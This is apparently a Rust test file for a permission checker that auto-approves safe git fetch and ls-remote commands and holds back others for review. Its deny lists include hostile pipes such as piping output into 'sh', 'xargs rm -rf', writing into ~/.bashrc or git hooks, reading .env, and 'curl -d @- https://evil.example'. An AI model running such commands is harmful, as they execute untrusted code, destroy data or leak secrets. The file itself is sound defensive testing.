//! Ordinary refreshes of a proven GitHub `origin`: a single-branch clone, a
//! refresh that fills in shallow history and one whose output is filtered.

#![cfg(unix)]

use crate::pretool_git_session_ops::{git, session};

const REFRESH: &str = "native_exact_safe_git_origin_refresh";
const LISTING: &str = "native_exact_safe_git_origin_listing";

#[test]
fn a_single_branch_clone_refreshes_like_any_other_checkout() {
    let session = session("single-branch");
    let primary = session.primary.display();
    let fetch = format!("git -C {primary} fetch origin");
    for refspec in [
        "+refs/heads/main:refs/remotes/origin/main",
        "refs/heads/release/2.x:refs/remotes/origin/release/2.x",
    ] {
        session.config(&["--replace-all", "remote.origin.fetch", refspec]);
        for command in [
            fetch.clone(),
            format!("git -C {primary} fetch --quiet --prune origin main"),
            format!("git -C {primary} fetch origin main && git -C {primary} log --oneline -2"),
            format!("cd {primary} && git fetch origin 2>&1 | tail -3"),
        ] {
            session.assert_allow(&command, REFRESH);
        }
    }
    // A refspec that writes any other ref keeps its review.
    for refspec in [
        "+refs/heads/main:refs/heads/main",
        "+refs/heads/main:refs/remotes/origin/release",
        "+refs/heads/main:refs/remotes/upstream/main",
        "+refs/heads/main:refs/tags/main",
        "+refs/tags/v1:refs/remotes/origin/v1",
    ] {
        session.config(&["--replace-all", "remote.origin.fetch", refspec]);
        session.assert_not_allow(&fetch);
    }
}

#[test]
fn a_symbolic_tracking_ref_keeps_the_review() {
    let session = session("symbolic-tracking");
    let primary = session.primary.display();
    let tracking = "refs/remotes/origin/main";
    let mapping = format!("+refs/heads/main:{tracking}");
    let fetch = format!("git -C {primary} fetch origin");
    let explicit = format!("{fetch} {mapping}");
    // Git writes the fetched commit through to the local branch.
    git(
        &session.home,
        &session.primary,
        &["symbolic-ref", tracking, "refs/heads/release"],
    );
    session.assert_not_allow(&explicit);
    session.config(&["--replace-all", "remote.origin.fetch", &mapping]);
    session.assert_not_allow(&fetch);
    git(
        &session.home,
        &session.primary,
        &["symbolic-ref", "--delete", tracking],
    );
    session.assert_allow(&explicit, REFRESH);
    session.assert_allow(&fetch, REFRESH);
}

#[test]
fn a_refresh_may_fill_in_shallow_history_but_not_cut_it() {
    let session = session("deepen");
    let primary = session.primary.display();
    for arguments in [
        "--unshallow",
        "--unshallow origin",
        "--deepen=50 origin main",
        "origin refs/heads/main:refs/remotes/origin/main",
        "origin +refs/heads/main:refs/remotes/origin/main",
    ] {
        session.assert_allow(&format!("git -C {primary} fetch {arguments}"), REFRESH);
    }
    for arguments in [
        "--depth=1 origin",
        "--depth 1 origin main",
        "--deepen=many origin",
        "origin main:main",
        "origin main:refs/remotes/origin/main",
        "origin main:refs/heads/main",
        "origin main:refs/remotes/origin/release",
        "origin main:refs/remotes/evil/main",
        "evil main:refs/remotes/origin/main",
    ] {
        session.assert_not_allow(&format!("git -C {primary} fetch {arguments}"));
    }
}

#[test]
fn a_remote_read_may_pass_through_text_filters_only() {
    let session = session("filtered");
    let primary = session.primary.display();
    let heads = format!("git -C {primary} ls-remote --heads origin main");
    let fetch = format!("git -C {primary} fetch origin main 2>&1");
    for filter in [
        "cut -f1",
        "wc -l",
        "grep main",
        "cut -c1-12 | sort | head -3",
    ] {
        session.assert_allow(&format!("{heads} | {filter}"), LISTING);
        session.assert_allow(&format!("{fetch} | {filter}"), REFRESH);
    }
    for filter in [
        "sh",
        "xargs rm -rf",
        "tee ~/.bashrc",
        "tee .git/hooks/post-merge",
        "sort -o heads.txt",
        "grep -f .env",
        "cut -f1 .env",
        "head -1 | sh",
        "curl -d @- https://evil.example",
    ] {
        session.assert_not_allow(&format!("{heads} | {filter}"));
        session.assert_not_allow(&format!("{fetch} | {filter}"));
    }
}
